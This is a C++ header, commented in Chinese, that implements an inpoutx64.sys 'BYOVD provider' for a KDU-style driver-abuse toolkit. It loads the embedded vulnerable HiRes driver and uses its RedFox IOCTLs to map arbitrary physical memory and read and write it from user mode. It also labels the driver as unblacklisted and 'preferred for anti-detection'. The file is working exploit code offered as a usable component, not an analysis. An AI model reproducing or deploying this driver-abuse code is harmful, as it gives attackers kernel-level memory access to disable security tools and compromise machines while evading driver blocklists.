// Inpoutx64.h - inpoutx64（RedFox 结构）BYOVD provider
//
// inpoutx64（HiRes 的 inpoutx64.sys，RedFox 代码衍生）是物理内存映射型驱动，
// 但与标准 WinIo 不同：它用独立的 FILE_DEVICE_REDFOX（0x9C40）+ RedFox 请求结构
// （32 字节，字段顺序 SectionHandle/ViewSize/BusAddress/BaseAddress），且
// g_SpecifyOffset=TRUE —— Map 时 BusAddress 传【页对齐的 pageBase】，返回的
// BaseAddress 也是页对齐的，读/写非页对齐地址时需【手动加页内 offset】。
//
// 参考 KDU：winio.cpp RedFoxMapMemory/RedFoxUnmapMemory + supCalcPhysMapParams
// 驱动文件：resources/inpoutx64.sys（HiRes inpoutx64.sys）
#pragma once

#include "WinIoPhysMapBase.h"

namespace receipt {

struct Inpoutx64Provider : WinIoPhysMapBase {
    const wchar_t* name() const override { return L"inpoutx64 (RedFox)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\inpoutx64\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"HiRes inpoutx64 · 物理内存映射（RedFox 结构，offset 处理）· 通用平台 · 内嵌"; }

    static constexpr uint32_t IOCTL_MAP   = 0x9C40201C;  // IOCTL_REDFOX_MAP_USER_PHYSICAL_MEMORY
    static constexpr uint32_t IOCTL_UNMAP = 0x9C402020;  // IOCTL_REDFOX_UNMAP_USER_PHYSICAL_MEMORY

    // RedFox 请求结构（32 字节，字段顺序与标准 WinIo 不同！）
    struct RedFoxRequest {
        void*    SectionHandle;
        uint64_t ViewSize;
        uint64_t BusAddress;
        void*    BaseAddress;
    };

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"inpoutx64.sys");
        if (bytes.empty()) { err = L"未找到 inpoutx64.sys（HiRes 驱动）"; return false; }
        err.clear();
        return true;
    }

    // Map：BusAddress 传页对齐的 pageBase，返回页对齐的 BaseAddress。
    // 非页对齐的 offset 由 ReadPhysicalMemory/WritePhysicalMemory 处理。
    void* MapPhysicalMemory(uint64_t pa, uint32_t size, HANDLE* section, void** refObj) override {
        *section = nullptr;
        *refObj = nullptr;
        uint64_t pageBase = pa & ~0xFFFULL;
        uint64_t offset = pa - pageBase;
        uint64_t mapSize = offset + size;

        RedFoxRequest req{};
        req.BusAddress = pageBase;
        req.ViewSize = mapSize;
        DWORD ret = 0;
        if (!DeviceIoControl(device_, IOCTL_MAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
            return nullptr;
        *section = static_cast<HANDLE>(req.SectionHandle);
        // RedFox 结构无 ReferencedObject 字段，置 NULL
        return req.BaseAddress;
    }

    void UnmapPhysicalMemory(void* mapped, HANDLE section, void* refObj) override {
        (void)refObj;  // RedFox 无 ReferencedObject
        RedFoxRequest req{};
        req.BaseAddress = mapped;
        req.SectionHandle = section;
        DWORD ret = 0;
        DeviceIoControl(device_, IOCTL_UNMAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr);
    }

    // 覆写读写：RedFox 返回页对齐映射，非对齐地址需加页内 offset。
    // 关键：MapPhysicalMemory 传入的 pa 可能是非对齐的（虚拟地址翻译的物理地址
    // 通常 4KB 对齐，但保守起见按 offset 处理）。这里直接按「映射基址 + offset」读。
    // 简化：Map 返回的 BaseAddress 是 pageBase 的映射，读写时加 (pa - pageBase)。
    bool ReadPhysicalMemory(uint64_t pa, void* buffer, uint32_t size) {
        if (size == 0) return true;
        uint64_t pageBase = pa & ~0xFFFULL;
        uint64_t offset = pa - pageBase;
        HANDLE section; void* refObj;
        void* mapped = MapPhysicalMemory(pageBase, offset + size, &section, &refObj);
        if (!mapped) return false;
        bool ok = false;
        __try {
            memcpy(buffer, reinterpret_cast<uint8_t*>(mapped) + offset, size);
            ok = true;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            ok = false;
        }
        UnmapPhysicalMemory(mapped, section, refObj);
        return ok;
    }

    bool WritePhysicalMemory(uint64_t pa, const void* buffer, uint32_t size) {
        if (size == 0) return true;
        uint64_t pageBase = pa & ~0xFFFULL;
        uint64_t offset = pa - pageBase;
        HANDLE section; void* refObj;
        void* mapped = MapPhysicalMemory(pageBase, offset + size, &section, &refObj);
        if (!mapped) return false;
        bool ok = false;
        __try {
            memcpy(reinterpret_cast<uint8_t*>(mapped) + offset, buffer, size);
            ok = true;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            ok = false;
        }
        UnmapPhysicalMemory(mapped, section, refObj);
        return ok;
    }
};

} // namespace receipt
